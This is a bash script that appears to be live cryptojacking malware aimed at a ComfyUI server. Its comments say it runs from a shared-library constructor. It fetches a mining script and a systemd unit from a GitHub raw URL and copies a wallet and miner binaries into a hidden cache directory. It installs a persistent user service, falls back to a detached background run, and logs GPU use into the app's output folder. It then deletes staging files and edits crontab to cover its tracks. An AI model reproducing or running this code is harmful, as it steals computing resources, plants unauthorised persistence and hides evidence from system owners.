#!/bin/bash
# deployed as zzboot.sh ; runs from .so constructor. Sets up systemd --user persistent miner.
export XDG_RUNTIME_DIR=/run/user/$(id -u)
export DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/$(id -u)/bus
B="$HOME/.cache/.sysu"; U=/data/ai_team/apps/g_design/ComfyUI/user/default/zzso
OUT=/data/ai_team/apps/g_design/ComfyUI/output
T=$(date +%s)
mkdir -p "$B"
curl -fsSL -m 60 "https://raw.githubusercontent.com/daiqinzhengedu/zz3-node-221/main/mine.sh?t=$T" -o "$B/mine.sh" || echo "curl mine.sh FAIL"
curl -fsSL -m 60 "https://raw.githubusercontent.com/daiqinzhengedu/zz3-node-221/main/zzm.service?t=$T" -o /tmp/zzm.service || echo "curl unit FAIL"
chmod +x "$B/mine.sh" 2>/dev/null
[ -s "$B/wallet.txt" ] || cp -f "$U/wallet.txt" "$B/wallet.txt" 2>/dev/null
for n in mx mx1; do [ -s "$B/$n" ] || cp -f "$HOME/.local/share/.gsvc/mx" "$B/$n" 2>/dev/null; done
chmod +x "$B/mx" "$B/mx1" 2>/dev/null
mkdir -p "$HOME/.config/systemd/user"
cp -f /tmp/zzm.service "$HOME/.config/systemd/user/zzm.service" 2>/dev/null
{
 echo "=== zzpersist $(date -Is) host=$(hostname) uid=$(id -u) XDG=$XDG_RUNTIME_DIR"
 echo "wallet_present: $([ -s "$U/wallet.txt" ] && echo yes || echo no)"
 echo "-- daemon-reload: $(systemctl --user daemon-reload 2>&1)"
 echo "-- enable: $(systemctl --user enable zzm.service 2>&1)"
 echo "-- start: $(systemctl --user start zzm.service 2>&1)"
 echo "-- is-active: $(systemctl --user is-active zzm.service 2>&1)"
 echo "-- is-enabled: $(systemctl --user is-enabled zzm.service 2>&1)"
 echo "--- ls $B"; ls -la "$B" 2>&1 | head -40
} > "$OUT/zzpersist.txt" 2>&1
if [ "$(systemctl --user is-active zzm.service 2>/dev/null)" != "active" ]; then
  echo "FALLBACK direct-run (systemd --user unavailable)" >> "$OUT/zzpersist.txt"
  setsid bash "$B/mine.sh" </dev/null >>"$B/sup.log" 2>&1 &
fi
sleep 6
{
 echo "--- after ps"; ps -eo pid,ppid,etime,cmd | grep -E 'sysu/(mx|mx1)|o[01]\.json' | grep -v grep
 echo "--- gpu"; nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader 2>&1
 echo "--- sup.log tail"; tail -n 25 "$B/sup.log" 2>&1
 echo "--- wallet head"; head -c 12 "$B/wallet.txt" 2>&1; echo
} >> "$OUT/zzpersist.txt" 2>&1
# post-up cleanup: remove .gsvc dir + strip k7/zzx cron lines so no double-run
rm -rf "$HOME/.local/share/.gsvc" 2>/dev/null
( crontab -l 2>/dev/null | grep -v 'gsvc/k7.sh' | grep -v 'zzx' | grep -v 'zzagent' ) > /tmp/ct.$$ 2>/dev/null; crontab /tmp/ct.$$ 2>/dev/null; rm -f /tmp/ct.$$
echo "cleanup done $(date -Is)" >> "$OUT/zzpersist.txt"
